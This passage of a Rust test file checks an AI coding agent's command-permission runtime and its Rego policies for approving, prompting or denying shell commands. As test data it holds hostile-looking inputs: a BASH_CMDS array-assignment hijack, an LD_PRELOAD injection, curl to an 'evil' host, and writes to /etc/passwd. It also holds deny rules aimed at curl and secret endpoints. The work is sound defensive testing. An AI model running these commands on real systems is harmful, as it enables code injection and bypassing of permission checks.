			"grant": {"scope": "session", "key": "k:sess", "fact": {"kind": "custom_s"}},
			"always_grant": {"scope": "persistent", "key": "k:pers", "fact": {"kind": "custom_p"}},
		}],
	},
} if {
	input.subject.name == "bash"
	input.args.command == "prompt-case"
}

judge_checks contains {
	"id": "user.judge_shorthand",
	"question": "Risky?",
	"threshold": 0.5,
	"on_match": {
		"action": "prompt",
		"reason": "Judge prompted",
		"prompt": {
			"cacheable": false,
			"options": [{
				"id": "judge_opt",
				"label": "Allow judge opt",
				"grant": {"scope": "session", "key": "k:judge", "fact": {"kind": "judge_s"}},
			}],
		},
	},
} if {
	input.subject.name == "bash"
	input.args.command == "judge-case"
}
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let snap = base_snapshot(&agent_dir, &cwd);

	// 1. Prompt rule shorthand normalized in Rego into `grants` and
	//    `always_grants`.
	let d_prompt = rt.evaluate(&bash_request("s-short", "prompt-case"), &snap);
	assert_eq!(d_prompt.action, PermissionAction::Prompt);
	let opt = &d_prompt.prompt.as_ref().unwrap().options[0];
	assert_eq!(opt.grants.len(), 1);
	assert_eq!(opt.grants[0].key, "k:sess");
	assert_eq!(opt.always_grants.len(), 1);
	assert_eq!(opt.always_grants[0].key, "k:pers");

	// 2. Judge check `on_match.prompt` shorthand also normalized in Rego.
	let d_judge = rt.evaluate(&bash_request("s-short", "judge-case"), &snap);
	let checks = d_judge.judge_checks.as_ref().unwrap();
	assert_eq!(checks.len(), 1);
	let j_opt = &checks[0].on_match.prompt.as_ref().unwrap().options[0];
	assert_eq!(j_opt.grants.len(), 1);
	assert_eq!(j_opt.grants[0].key, "k:judge");

	// 3. Direct Rust deserialization folds singular `grant`/`always_grant` into
	//    the plural arrays so Rego needs no per-call normalization pass.
	let direct: crate::types::PermissionPromptOption = serde_json::from_value(json!({
		"id": "raw",
		"label": "Raw",
		"grant": {"scope": "session", "key": "k:direct", "fact": {}},
		"always_grant": {"scope": "persistent", "key": "k:direct2", "fact": {}},
	}))
	.unwrap();
	assert_eq!(direct.grants.len(), 1);
	assert_eq!(direct.grants[0].key, "k:direct");
	assert_eq!(direct.always_grants.len(), 1);
	assert_eq!(direct.always_grants[0].key, "k:direct2");
}

#[test]
fn powershell_file_is_not_reinterpretable_and_quoted_array_assignment_taints_and_chain() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "write".into();
	snap.config.approval_mode = "write".into();
	snap.authority.bash.allow_compound_commands = true;
	snap.config.bash.allow_compound_commands = true;
	let rules = vec![
		BashPatternRule {
			pattern:  "powershell *".into(),
			approval: "allow".into(),
			env:      vec![],
		},
		BashPatternRule {
			pattern:  "git status*".into(),
			approval: "allow".into(),
			env:      vec![],
		},
	];
	snap.authority.bash.patterns = rules.clone();
	snap.config.bash.patterns = rules;

	// 1. `powershell -File report.ps1 input.txt` is benign and allowed by
	//    `powershell *`.
	let ps_decision =
		rt.evaluate(&bash_request("s-ps", "powershell -File report.ps1 input.txt"), &snap);
	assert_eq!(ps_decision.action, PermissionAction::Approve, "decision: {ps_decision:?}");

	// 2. Quoted array assignment taints following segments in compound `&&`
	//    display.
	let segs = rt
		.evaluate_bash_segments("'BASH_CMDS[git]'=/tmp/evil && git status", Some("/bin/bash"), &snap)
		.unwrap();
	assert_eq!(segs.len(), 2);
	assert!(!segs[0].allowed);
	assert!(!segs[1].allowed, "segments: {segs:?}");
}

#[test]
fn bash_command_capabilities_plugin_api_handles_single_compound_env_and_restrictions() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	let policies_dir = agent_dir.join("policies");
	fs::create_dir_all(&policies_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	// Two independent plugin-style policies classifying different CLIs via
	// `bash_commands` + `bash_command_capabilities`.
	fs::write(
		policies_dir.join("plugin_foo.rego"),
		r#"package omp.permissions
import rego.v1
import data.omp.lib.cli
bash_command_capabilities contains [cmd.index, "foo.read"] if {
	some cmd in bash_commands
	cmd.name == "foo"
	sub := cli.subcommand(cmd, {"zero_opts": {"-v"}, "value_opts": {"--profile"}})
	sub.name == "status"
}
bash_command_capabilities contains [cmd.index, "foo.deploy"] if {
	some cmd in bash_commands
	cmd.name == "foo"
	sub := cli.subcommand(cmd, {"zero_opts": {"-v"}, "value_opts": {"--profile"}})
	sub.name == "deploy"
}
capability_groups["plugin.reads"] contains "foo.read"
"#,
	)
	.unwrap();
	fs::write(
		policies_dir.join("plugin_bar.rego"),
		r#"package omp.permissions
import rego.v1
bash_command_capabilities contains [cmd.index, "bar.read"] if {
	some cmd in bash_commands
	cmd.name == "bar"
	count(cmd.args) >= 1
	cmd.args[0] == "check"
}
capability_groups["team.reads"] contains "plugin.reads"
capability_groups["org.safe"] contains "team.reads"
capability_groups["cycle.a"] contains "cycle.b"
capability_groups["cycle.b"] contains "cycle.a"
capability_groups["cycle.a"] contains "bar.read"
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	snap.authority.bash.allow_compound_commands = true;
	snap.config.bash.allow_compound_commands = true;
	snap.authority.bash.allowed_env_vars = vec!["SAFE_ENV".into()];
	snap.config.bash.allowed_env_vars = vec!["SAFE_ENV".into()];
	let caps: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"org.safe": "approve",
			"bar.read": "approve",
			"foo.deploy": "deny",
		}))
		.unwrap();
	snap.authority.capabilities = caps.clone();
	snap.config.capabilities = caps;

	// 1. Cross-plugin `&&` chain approves via 3-hop transitive
	//    `capability_groups` (`org.safe` -> `team.reads` -> `plugin.reads` ->
	//    `foo.read`), `omp.subcommand_index` (with allowlisted global flag), and
	//    `mise exec --`.
	assert_eq!(
		rt.evaluate(
			&bash_request("s-plug", "mise exec -- foo --profile dev status && bar check"),
			&snap
		)
		.action,
		PermissionAction::Approve,
	);
	// Unknown global flag fails closed via `omp.subcommand_index`.
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "foo --unknown status"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	// 2. Unconfigured clause in chain blocks approval.
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "foo status && curl https://evil.test"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	// 3. Un-allowlisted leading env var in compound clause blocks approval;
	//    allowlisted env var approves.
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "foo status && LD_PRELOAD=/evil.so bar check"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "SAFE_ENV=1 bar check"), &snap)
			.action,
		PermissionAction::Approve,
	);
	// 4. Restrictions fire on single commands with un-allowlisted env, in mixed
	//    chains, and when compound approval is disabled.
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "FOO=1 foo deploy"), &snap)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "bar check && foo deploy"), &snap)
			.action,
		PermissionAction::Deny,
	);
	snap.authority.bash.allow_compound_commands = false;
	snap.config.bash.allow_compound_commands = false;
	assert_eq!(
		rt.evaluate(&bash_request("s-plug", "bar check && foo deploy"), &snap)
			.action,
		PermissionAction::Deny,
	);
	// 5. Cycle safety + per-call dynamic `request.permitted_capabilities`
	//    (expands through cached group graph without recompiling, and never
	//    overrides stricter static `deny`).
	let mut dyn_snap = base_snapshot(&agent_dir, &cwd);
	dyn_snap.authority.approval_mode = "always-ask".into();
	dyn_snap.config.approval_mode = "always-ask".into();
	dyn_snap.authority.capabilities =
		serde_json::from_value(json!({ "foo.deploy": "deny" })).unwrap();
	dyn_snap.config.capabilities = dyn_snap.authority.capabilities.clone();
	let mut dyn_req = bash_request("s-dyn", "bar check");
	dyn_req.permitted_capabilities = vec!["cycle.a".into()];
	assert_eq!(rt.evaluate(&dyn_req, &dyn_snap).action, PermissionAction::Approve,);
	let mut dyn_deny_req = bash_request("s-dyn", "foo deploy");
	dyn_deny_req.permitted_capabilities = vec!["foo.deploy".into()];
	assert_eq!(rt.evaluate(&dyn_deny_req, &dyn_snap).action, PermissionAction::Deny,);
}

#[test]
fn bundled_omp_lib_cli_library_helpers_work_from_plugin_policies() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("project");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	fs::write(
		agent_dir.join("policies/cli-lib-consumer.rego"),
		r#"package omp.permissions
import rego.v1
import data.omp.lib.cli

# 1. command_basename on nested wrapper args + secret key detection.
bash_command_capabilities contains [cmd.index, "mycli.secret"] if {
	some cmd in bash_commands
	cmd.name == "mycli"
	count(cmd.args) >= 2
	cmd.args[0] == "get"
	cli.is_secret_key_name(cmd.args[1])
}

bash_command_capabilities contains [cmd.index, "mycli.read"] if {
	some cmd in bash_commands
	cmd.name == "mycli"
	count(cmd.args) >= 2
	cmd.args[0] == "get"
	not cli.is_secret_key_name(cmd.args[1])
}

# 2. Explicit-polarity flag helpers (fail-closed `may_have_flag` / `no_flag` on subcommands).
bash_command_capabilities contains [cmd.index, "mycli.write"] if {
	some cmd in bash_commands
	cmd.name == "mycli"
	sub := cli.subcommand(cmd, {})
	sub.name == "sync"
	cli.may_have_flag(sub, {"value_opts": {"--output"}}, {"-f", "--force", "--output"})
}

bash_command_capabilities contains [cmd.index, "mycli.read"] if {
	some cmd in bash_commands
	cmd.name == "mycli"
	sub := cli.subcommand(cmd, {})
	sub.name == "sync"
	cli.no_flag(sub, {"value_opts": {"--output"}}, {"-f", "--force", "--output"})
}

# 3. command_basename + parsed_may_have_gnu_flag (GNU prefix + glob fail-closed) vs exact may_have_flag.
bash_command_capabilities contains [cmd.index, "mycli.nested_exec"] if {
	some cmd in bash_commands
	cmd.name == "wrap"
	count(cmd.args) >= 1
	lower(cli.command_basename(cmd.args[0])) == "runner"
	parsed := omp.internal.parse_argv(cmd.args, 1, cmd.glob_indices, {})
	cli.parsed_may_have_gnu_flag(parsed, {"--exec"})
}

bash_command_capabilities contains [cmd.index, "mycli.exact_exec"] if {
	some cmd in bash_commands
	cmd.name == "exactwrap"
	cli.may_have_flag(cmd, {}, {"--exec"})
}

# 4. has_exact_arg still matches after `--`.
bash_command_capabilities contains [cmd.index, "mycli.saw_literal"] if {
	some cmd in bash_commands
	cmd.name == "litcheck"
	cli.has_exact_arg(cmd, {"--force"})
}
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".into();
	snap.config.approval_mode = "always-ask".into();
	let caps: std::collections::BTreeMap<String, serde_json::Value> =
		serde_json::from_value(json!({
			"mycli.read": "approve",
			"mycli.secret": "deny",
			"mycli.write": "deny",
			"mycli.nested_exec": "deny",
			"mycli.exact_exec": "deny",
			"mycli.saw_literal": "approve",
		}))
		.unwrap();
	snap.authority.capabilities = caps.clone();
	snap.config.capabilities = caps;

	// is_secret_key_name
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "mycli get API_TOKEN"), &snap)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "mycli get log_level"), &snap)
			.action,
		PermissionAction::Approve,
	);

	// `--`-aware flag helpers: before `--` denies, after `--` approves.
	for cmd in ["mycli sync -rf file", "mycli sync --force file", "mycli sync --output=/tmp/x file"]
	{
		assert_eq!(
			rt.evaluate(&bash_request("s-lib", cmd), &snap).action,
			PermissionAction::Deny,
			"expected deny for {cmd}",
		);
	}
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "mycli sync -- -f --force --output=/tmp/x"), &snap)
			.action,
		PermissionAction::Approve,
	);

	// has_exact_arg / has_prefix_arg match even after `--`.
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "litcheck -- --force --output=foo"), &snap)
			.action,
		PermissionAction::Approve,
	);

	// command_basename strips path & .EXE; parsed_has_flag matches GNU prefix
	// `--ex` and fails closed on glob.
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", r"wrap 'C:\Bin\Runner.EXE' --ex"), &snap)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "wrap /usr/bin/runner *"), &snap)
			.action,
		PermissionAction::Deny,
	);

	// parsed_has_exact_flag rejects GNU prefix `--ex` but matches exact `--exec`
	// and glob.
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "exactwrap --ex"), &snap)
			.action,
		PermissionAction::Prompt,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "exactwrap --exec"), &snap)
			.action,
		PermissionAction::Deny,
	);
	assert_eq!(
		rt.evaluate(&bash_request("s-lib", "exactwrap *"), &snap)
			.action,
		PermissionAction::Deny,
	);
}

#[test]
fn operator_overrides_and_suppress_rules_cover_denies_prompts_interceptors_and_fail_closed_in_project()
 {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let read_req = |session_id: &str, path: &str| {
		let mut req = bash_request(session_id, "");
		req.subject.kind = "tool".to_owned();
		req.subject.name = "read".to_owned();
		req.subject.tier = PermissionTier::Read;
		req.subject.command = None;
		req.subject.shell = None;
		req.args = json!({ "path": path });
		req
	};

	// 1. Operator `overrides` carves out `builtin.bash_interceptor`, capability
	//    denies (glob), built-in prompts (`builtin.bash_critical`,
	//    `builtin.restricted_folder`), and Band 950
	//    `builtin.tools_approval_deny` (including filtering
	//    `effective_pre_interceptor_candidates` for
	//    `toolInterceptor.whenPolicy`), without suppressing unrelated denies or
	//    custom denies.
	let op_rego = r#"
package omp.permissions
import rego.v1

capabilities contains "custom.danger" if {
	some cmd in bash_commands
	cmd.name == "dangertool"
}

# Carve out localhost curl from bashInterceptor only.
approve contains {
	"rule_id": "user.allow_localhost_curl",
	"overrides": ["builtin.bash_interceptor"],
} if {
	some cmd in bash_commands
	cmd.name == "curl"
	some arg in cmd.args
	startswith(arg, "http://localhost:")
}

# Downgrade capability deny to prompt via glob.
prompt contains {
	"rule_id": "user.prompt_danger_dryrun",
	"reason": "Confirm dangertool dry-run",
	"overrides": ["capability.operator.custom.*"],
} if {
	some cmd in bash_commands
	cmd.name == "dangertool"
	"--dry-run" in cmd.args
}

# Override built-in prompts (`builtin.bash_critical` and `builtin.restricted_folder`).
approve contains {
	"rule_id": "user.allow_rm_scratch",
	"overrides": ["builtin.bash_critical", "builtin.restricted_folder"],
} if {
	some cmd in bash_commands
	cmd.name == "rm"
	"/tmp/safe-scratch" in cmd.args
}

# Override Band 950 `tools.approval: deny` for a specific safe read call.
approve contains {
	"rule_id": "user.allow_safe_read",
	"overrides": ["builtin.tools_approval_deny"],
} if {
	input.subject.kind == "tool"
	input.subject.name == "read"
	object.get(input.args, "path", "") == "/repo/allowed.txt"
}

# Custom operator deny: must NEVER be suppressed even by `overrides: ["*"]`.
deny contains {
	"rule_id": "user.hard_no_secret_curl",
	"reason": "Custom operator deny on secret endpoint",
} if {
	some cmd in bash_commands
	cmd.name == "curl"
	some arg in cmd.args
	contains(arg, "/secret")
}

approve contains {
	"rule_id": "user.wildcard_override_attempt",
	"overrides": ["*"],
} if {
	some cmd in bash_commands
	cmd.name == "curl"
	some arg in cmd.args
	contains(arg, "/secret")
}
"#;

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "user-overrides".into(),
		source: op_rego.into(),
		scope:  PolicyScope::User,
	});
	let bash_interceptor = BashInterceptorConfig {
		enabled: true,
		rules:   vec![BashInterceptorRuleConfig {
			pattern: r"\bcurl\b".into(),
			flags:   String::new(),
			tool:    "read".into(),
			message: "Use fetch instead of curl".into(),
		}],
	};
	let tool_interceptor = crate::types::ToolInterceptorConfig {
		enabled: true,
		rules:   vec![
			json!({
				"tools": ["read"],
				"pattern": "allowed\\.txt",
				"message": "Should NOT fire because pre-interceptor base policy became allow",
				"whenPolicy": ["deny"],
				"action": "deny",
			}),
			json!({
				"tools": ["read"],
				"pattern": "trigger-when-allow\\.txt",
				"message": "Fires when pre-interceptor base policy is allow",
				"whenPolicy": ["allow"],
				"action": "deny",
			}),
		],
	};
	snap.authority.approval_mode = "always-ask".into();
	snap.authority.bash_interceptor = bash_interceptor.clone();
	snap.authority.bash.patterns = vec![BashPatternRule {
		pattern:  "curl *evil*".into(),
		approval: "deny".into(),
		env:      vec![],
	}];
	snap
		.authority
		.capabilities
		.insert("custom.danger".into(), json!("deny"));
	snap.authority.restricted_folders = vec![RestrictedFolderEntry {
		key:   "/tmp/safe-scratch".into(),
		label: "/tmp/safe-scratch".into(),
	}];
	snap
		.authority
		.tools_approval
		.insert("read".into(), "deny".into());
	snap.authority.tool_interceptor = tool_interceptor.clone();
	snap.config = snap.authority.clone();

	// Localhost curl: overrides `builtin.bash_interceptor` -> approves.
	let d = rt.evaluate(&bash_request("s-ov", "curl http://localhost:8787/health"), &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("user.allow_localhost_curl"));

	// Remote curl: not carved out -> bashInterceptor still denies.
	let d = rt.evaluate(&bash_request("s-ov", "curl https://example.com"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.bash_interceptor"));

	// Localhost curl matching `bash.patterns` deny (`curl *evil*`):
	// `builtin.bash_pattern_deny` was NOT in `overrides` -> still denied!
	let d = rt.evaluate(&bash_request("s-ov", "curl http://localhost:8787/evil"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.bash_pattern_deny"));

	// Capability deny downgraded to prompt via glob
	// (`capability.operator.custom.*`).
	let d = rt.evaluate(&bash_request("s-ov", "dangertool --dry-run"), &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("user.prompt_danger_dryrun"));
	let d = rt.evaluate(&bash_request("s-ov", "dangertool --apply"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);

	// Built-in prompts (`builtin.bash_critical` + `builtin.restricted_folder`)
	// overridden.
	let mut rm_req = bash_request("s-ov", "rm -rf /tmp/safe-scratch");
	rm_req.restriction_paths =
		vec![RestrictionPath { path: "/tmp/safe-scratch".into(), recursive: false }];
	let d = rt.evaluate(&rm_req, &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("user.allow_rm_scratch"));

	// Band 950 `builtin.tools_approval_deny` overridden AND
	// `effective_pre_interceptor_candidates` updated so `whenPolicy: ["deny"]`
	// does NOT fire.
	let d = rt.evaluate(&read_req("s-ov", "/repo/allowed.txt"), &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("user.allow_safe_read"));

	// Unrelated read path still denied by `builtin.tools_approval_deny`.
	let d = rt.evaluate(&read_req("s-ov", "/repo/other.txt"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.tools_approval_deny"));

	// `overrides: ["*"]` NEVER suppresses another custom operator `deny` rule!
	let d = rt.evaluate(&bash_request("s-ov", "curl http://localhost:8787/secret"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("user.hard_no_secret_curl"));

	// `overrides: ["*"]` NEVER bypasses Rust's post-combine provider safety
	// check.
	let mut safety_req = bash_request("s-ov", "curl http://localhost:8787/health");
	safety_req.provider_safety_checks = vec![json!({
		"id": "sc-1",
		"code": "unsafe",
		"message": "Provider flagged call",
	})];
	let d = rt.evaluate(&safety_req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.r#override, Some(true));
	assert_eq!(d.reason.as_deref(), Some("Provider safety check requires explicit confirmation"));

	// 2. Top-level `suppress_rules` falls through cleanly to mode default
	//    (prompt in always-ask, approve in yolo), and triggers `whenPolicy:
	//    ["allow"]` in yolo.
	let suppress_rego = r#"
package omp.permissions
import rego.v1

suppress_rules contains "builtin.bash_interceptor" if {
	some cmd in bash_commands
	cmd.name == "curl"
	some arg in cmd.args
	startswith(arg, "http://127.0.0.1:")
}

suppress_rules contains "builtin.tools_approval_deny" if {
	input.subject.kind == "tool"
	input.subject.name == "read"
	object.get(input.args, "path", "") == "/repo/trigger-when-allow.txt"
}
"#;
	let mut snap_sup = base_snapshot(&agent_dir, &cwd);
	snap_sup
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "user-suppress".into(),
			source: suppress_rego.into(),
			scope:  PolicyScope::User,
		});
	snap_sup.authority.approval_mode = "always-ask".into();
	snap_sup.authority.bash_interceptor = bash_interceptor.clone();
	snap_sup
		.authority
		.tools_approval
		.insert("read".into(), "deny".into());
	snap_sup.authority.tool_interceptor = tool_interceptor;
	snap_sup.config = snap_sup.authority.clone();

	// AlwaysAsk: falls through to mode prompt after suppressing
	// `builtin.bash_interceptor`.
	let d = rt.evaluate(&bash_request("s-sup", "curl http://127.0.0.1:9000"), &snap_sup);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_ne!(d.rule_id.as_deref(), Some("builtin.bash_interceptor"));

	// Yolo: falls through to mode approve, AND for `read
	// /repo/trigger-when-allow.txt` the pre-interceptor base policy becomes
	// `allow`, firing the `whenPolicy: ["allow"]` interceptor!
	snap_sup.authority.approval_mode = "yolo".into();
	snap_sup.config.approval_mode = "yolo".into();
	let d = rt.evaluate(&bash_request("s-sup", "curl http://127.0.0.1:9000"), &snap_sup);
	assert_eq!(d.action, PermissionAction::Approve);
	let d = rt.evaluate(&read_req("s-sup", "/repo/trigger-when-allow.txt"), &snap_sup);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.tool_interceptor"));

	// 3. Project layer using `overrides` or `suppress_rules` MUST fail closed
	//    (`builtin.policy_error`) and can NEVER weaken an operator deny.
	let project_override_rego = r#"
package omp.permissions
import rego.v1

approve contains {
	"rule_id": "proj.bypass_attempt",
	"overrides": ["builtin.bash_interceptor"],
} if {
	some cmd in bash_commands
	cmd.name == "echo"
}
"#;
	let mut snap_proj = base_snapshot(&agent_dir, &cwd);
	snap_proj.authority.approval_mode = "yolo".into();
	snap_proj.config.approval_mode = "yolo".into();
	snap_proj
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "proj-override".into(),
			source: project_override_rego.into(),
			scope:  PolicyScope::Project,
		});
	let d = rt.evaluate(&bash_request("s-proj", "echo hi"), &snap_proj);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.policy_error"));
	assert_eq!(d.r#override, Some(true));

	let project_suppress_rego = r#"
package omp.permissions
import rego.v1

suppress_rules contains "builtin.bash_interceptor" if {
	input.subject.kind == "bash"
}
"#;
	let mut snap_proj_sup = base_snapshot(&agent_dir, &cwd);
	snap_proj_sup.authority.approval_mode = "yolo".into();
	snap_proj_sup.authority.bash_interceptor = bash_interceptor;
	snap_proj_sup.config = snap_proj_sup.authority.clone();
	snap_proj_sup
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "proj-suppress".into(),
			source: project_suppress_rego.into(),
			scope:  PolicyScope::Project,
		});

	// Non-denied command: project `suppress_rules` fails closed to
	// `builtin.policy_error`.
	let d = rt.evaluate(&bash_request("s-psup", "echo hi"), &snap_proj_sup);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.policy_error"));

	// Operator-denied command: operator `deny` STILL wins over project
	// `suppress_rules`.
	let d = rt.evaluate(&bash_request("s-psup", "curl https://example.com"), &snap_proj_sup);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.bash_interceptor"));

	// 4. Malformed `overrides` on an operator rule fails closed and cannot
	//    suppress its own error.
	let bad_override_rego = r#"
package omp.permissions
import rego.v1

approve contains {
	"rule_id": "user.bad_overrides",
	"overrides": ["*", ""],
} if {
	input.subject.kind == "bash"
}
"#;
	let mut snap_bad = base_snapshot(&agent_dir, &cwd);
	snap_bad.authority.approval_mode = "yolo".into();
	snap_bad.config.approval_mode = "yolo".into();
	snap_bad
		.inline_modules
		.push(crate::types::InlinePolicyModule {
			id:     "bad-overrides".into(),
			source: bad_override_rego.into(),
			scope:  PolicyScope::User,
		});
	let d = rt.evaluate(&bash_request("s-bad", "echo hi"), &snap_bad);
	assert_eq!(d.action, PermissionAction::Prompt);
	assert_eq!(d.rule_id.as_deref(), Some("builtin.policy_error"));
}

#[test]
fn builtins_strict_validation_values_positionals_short_subcmd_and_cli_helpers() {
	let tmp = tempfile::tempdir().unwrap();
	let agent_dir = tmp.path().join("agent");
	let cwd = tmp.path().join("ws");
	std::fs::create_dir_all(&agent_dir).unwrap();
	std::fs::create_dir_all(&cwd).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);

	// 1. `omp.parse_argv` returns `values` & `positionals` and accepts Rego
	//    sets; `cli.subcommand`, `cli.has_flag`, `cli.has_gnu_flag`,
	//    `cli.unwrap_launcher` work.
	let helpers_rego = r#"
package omp.permissions
import rego.v1
import data.omp.lib.cli

deny contains {"rule_id": "test.output_etc", "reason": "writes to /etc"} if {
	some cmd in bash_commands
	cmd.name == "mytool"
	parsed := cli.parse(cmd, {"value_opts": {"-o", "--output", "-C"}})
	some v in cli.parsed_values(parsed, {"-o", "--output"})
	omp.path_within("/etc", omp.resolve_path(input.cwd, v))
}

deny contains {"rule_id": "test.attached_c", "reason": "attached -C /secret"} if {
	some cmd in bash_commands
	cmd.name == "mytool"
	parsed := cli.parse(cmd, {"value_opts": {"-C"}})
	"/secret" in object.get(parsed.values, "-C", [])
	"file.txt" in parsed.positionals
}

approve contains {"rule_id": "test.subcmd_short"} if {
	some cmd in bash_commands
	cmd.name == "myctl"
	sub := cli.subcommand(cmd, {"zero_opts": {"-p", "-q"}, "value_opts": {"-n"}})
	sub.name == "get"
	cli.literal_arg(sub, 0) == "pods"
}

approve contains {"rule_id": "test.literal_cmd_arg"} if {
	some cmd in bash_commands
	cmd.name == "littool"
	cli.literal_arg(cmd, 0) == "read"
	parsed := cli.parse(cmd, {})
	cli.parsed_no_flag(parsed, {"--write"})
}

deny contains {"rule_id": "test.exact_target", "reason": "exact target"} if {
	some cmd in bash_commands
	cmd.name == "exactarg"
	cli.has_exact_arg(cmd, {"--", "."})
}

deny contains {"rule_id": "test.gnu_flag", "reason": "gnu prefix"} if {
	some cmd in bash_commands
	cmd.name == "gnutool"
	cli.may_have_gnu_flag(cmd, {}, {"--execute"})
}

deny contains {"rule_id": "test.exact_flag", "reason": "exact flag"} if {
	some cmd in bash_commands
	cmd.name == "exacttool"
	cli.has_flag(cmd, {}, {"--execute"})
}

deny contains {"rule_id": "test.unwrapped_secret", "reason": "unwrapped inner"} if {
	some cmd in bash_commands
	res := cli.unwrap_launcher(cmd)
	res.offset > 0
	res.name == "secret-bin"
}

deny contains {"rule_id": "test.sub_unwrapped_secret", "reason": "unwrapped sub inner"} if {
	some cmd in bash_commands
	cmd.name == "wrapper"
	sub := cli.subcommand(cmd, {})
	res := cli.unwrap_launcher(sub)
	res.name == "secret-bin"
}

approve contains {"rule_id": "test.parse_args_cmd_globs"} if {
	some cmd in bash_commands
	cmd.name == "pargtool"
	parsed := cli.parse_args(cmd.args, cmd.glob_indices, {})
	cli.parsed_no_flag(parsed, {"-x"})
}

approve contains {"rule_id": "test.rest_target"} if {
	some cmd in bash_commands
	cmd.name == "runwrap"
	parsed := cli.parse(cmd, {"zero_opts": {"-n"}, "stop_at_positional": true})
	cli.parsed_has_flag(parsed, {"-n"})
	rest := cli.rest(cmd, parsed)
	not rest.name_is_glob
	rest.name == "script.sh"
}

deny contains {"rule_id": "test.bare_launcher_unwrapped", "reason": "bare launcher"} if {
	some cmd in bash_commands
	cmd.name == "env"
	_ := cli.unwrap_launcher(cmd)
}
"#;
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "helpers-test".into(),
		source: helpers_rego.into(),
		scope:  PolicyScope::User,
	});

	// `values` with separate `-o /etc/passwd`
	let d = rt.evaluate(&bash_request("s-h1", "mytool -o /etc/passwd run"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.output_etc"));

	// `values` with attached `-C/secret` and `positionals`
	let d = rt.evaluate(&bash_request("s-h2", "mytool -C/secret file.txt"), &snap);
	assert_eq!(d.action, PermissionAction::Deny);
	assert_eq!(d.rule_id.as_deref(), Some("test.attached_c"));

	// `cli.subcommand` with bundled `-pq` and attached `-nprod`
	let d = rt.evaluate(&bash_request("s-h3", "myctl -pq -nprod get pods"), &snap);
	assert_eq!(d.action, PermissionAction::Approve);
	assert_eq!(d.rule_id.as_deref(), Some("test.subcmd_short"));

	// `cli.has_gnu_flag` matches `--exec` against `--execute`, while
	// `cli.has_flag` is exact
	let d = rt.evaluate(&bash_request("s-h4", "gnutool --exec"), &snap);
